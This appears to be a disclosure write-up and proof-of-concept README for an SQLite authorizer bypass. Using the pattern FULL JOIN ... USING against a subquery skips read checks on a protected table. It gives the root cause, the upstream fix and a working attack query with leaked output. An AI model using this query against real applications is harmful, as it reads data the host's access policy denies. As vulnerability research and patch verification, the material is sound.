# SqlPicklock — SQLite `FULL JOIN … USING` authorizer bypass

| Product (version) | CVSS | CWE |
|---|---|---|
| SQLite 3.54.1 (latest release, 2026-10-16) | 6.5 MEDIUM — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` | CWE-863 Incorrect Authorization |

**Fix:** [b95bb0a82c50](https://github.com/sqlite/sqlite/commit/b95bb0a82c5012f260946b043b1b1394f574ae34) (2026-12-20) — *"When checking authorization for the terms of the coalesce() that implements an unqualified FULL JOIN USING column, use the schema of each term's own table rather than that of the last match, so that the check is not skipped when the last match is a subquery or CTE."*

**Status:** UNRELEASED. SQLite 3.54.1 is the newest release and still contains the vulnerable code (verified against the unmodified 3.54.1 amalgamation). The fix is only on trunk (post-3.54.1); the 37-line upstream regression test is `test/auth.test` `auth-9.6`–`auth-9.10`.

---

## Root cause

An unqualified column in a `FULL JOIN … USING(col)` is rewritten into a
`coalesce()` over every source column that matched the name (`src/resolve.c`
`lookupName()`). When the host has installed an authorizer
(`sqlite3_set_authorizer()`), each term of that `coalesce()` must be checked
with `sqlite3AuthRead()`. Vulnerable code passes **`pSchema` — the schema of
the LAST name match** — for every term:

```c
/* src/resolve.c @ 15644ae (parent of the fix), lines 870-873 */
for(i=0; i<pFJMatch->nExpr; i++){
  assert( pFJMatch->a[i].pExpr->op==TK_COLUMN );
  sqlite3AuthRead(pParse,pFJMatch->a[i].pExpr,pSchema,pNC->pSrcList);
}
```

When the last match belongs to a subquery or CTE, `pSchema` is `NULL`.
`sqlite3AuthRead()` (`src/auth.c`) then computes `sqlite3SchemaToIndex(db, NULL)`
and returns **before ever invoking the host's authorizer**:

```c
/* src/auth.c @ 15644ae, lines 151-156 */
iDb = sqlite3SchemaToIndex(pParse->db, pSchema);
if( iDb<0 ){
  /* An attempt to read a column out of a subquery or other
  ** temporary table. */
  return;
}
```

So the earlier real-table terms of the `coalesce()` — including
`secrets.x` — are never checked. A host that relies on the authorizer to deny
`SQLITE_READ` on a protected table (documented access-control mechanism:
`sqlite3_set_authorizer`) returns the protected column to the unauthorised
query.

## Fix

For each term, use the term's **own** table schema:

```c
/* b95bb0a82c50 */
for(i=0; i<pFJMatch->nExpr; i++){
  Expr *pE = pFJMatch->a[i].pExpr;
  assert( pE->op==TK_COLUMN );
  assert( pE->y.pTab!=0 );
  /* Use the schema of the table that this term reads, which may
  ** differ from pSchema, the schema of the last match. */
  sqlite3AuthRead(pParse, pE, pE->y.pTab->pSchema, pNC->pSrcList);
}
```

## Exploit chain (PoC)

`build/exploit.c` is the attacker's query: a host policy denies `SQLITE_READ`
on `secrets`, but the query joins the protected table against a subquery in a
`FULL JOIN … USING(x)` (the exact upstream regression shape `auth-9.6`):

```sql
SELECT x FROM secrets FULL JOIN (SELECT NULL AS x) USING(x);
```

1. The last name match for `x` is the subquery `(SELECT NULL AS x)` → `pSchema = NULL`.
2. Vulnerable build: `sqlite3AuthRead()` returns at `iDb < 0` for **both**
   `coalesce()` terms; the authorizer callback is called **0 times** for
   `secrets`; the query runs and returns the protected value.
3. Fixed build: each term is checked with its own table's schema → the host
   authorizer denies `SQLITE_READ secrets.x` → `access to secrets.x is prohibited`.

`run.sh` links the same driver twice — against the unmodified **SQLite 3.54.1**
release amalgamation (`vendor/sqlite3-vuln.c`) and against the same
amalgamation with the 4-line `b95bb0a82c50` hunk applied
(`vendor/sqlite3-fixed.c`) — and runs both.

```
vulnerable (3.54.1):
  [leak] row 0: TOP-SECRET-PW-4F9A
  result: query SUCCEEDED, authorizer deny calls=0, leaked=1      # SQL-PICKLOCK-AUTH-BYPASS-CONFIRMED

fixed (3.54.1 + b95bb0a82c50):
  result: query BLOCKED by authorizer (access to secrets.x is prohibited)   # SQL-PICKLOCK-BYPASS-BLOCKED
```

## Exploitability assessment (honest scope)

- **Real vulnerability / security boundary:** `sqlite3_set_authorizer()` is
  SQLite's documented access-control API — applications use it to constrain
  untrusted SQL (e.g. per-tenant query sandboxes, embedded SQL consoles,
  extensions that expose a read-only subset of tables). The fix is committed
  upstream with a regression test asserting `access to t1.x is prohibited`.
- **Reachability (AV:N/PR:L):** the attacker must be able to submit a `SELECT`
  containing an unqualified `USING` column that is also projected by a subquery
  or CTE in a `FULL JOIN`. That is ordinary SQL the policy is supposed to allow
  in a constrained-query deployment; the authorizer is precisely the component
  that must then block the protected table. No memory corruption, no special
  configuration beyond enabling an authorizer.
- **Impact:** confidentiality — any table whose `SQLITE_READ` the policy denies
  can be read by joining it to a subquery/CTE in a `FULL JOIN … USING`
  (and `NATURAL FULL JOIN` with a CTE/subquery, per upstream `auth-9.7`–`9.10`).
  No write primitive is claimed; the bypass is on reads.
- **Not affected:** applications that do not use `sqlite3_set_authorizer()`, or
  that reject unqualified `USING` columns / subqueries before SQLite.

## Files / run

- `build/exploit.c` — driver (authorizer policy + attack query).
- `run.sh` — builds vuln and fixed binaries with `zig cc` and prints the
  differential; exits 0 on `SQL-PICKLOCK-AUTH-BYPASS-CONFIRMED`.
- `vendor/sqlite3-vuln.c`, `vendor/sqlite3-fixed.c`, `vendor/sqlite3.h` —
  official SQLite 3.54.1 amalgamation (`sqlite-amalgamation-3540100.zip`) and
  the 4-line fix applied.

```sh
bash run.sh
```
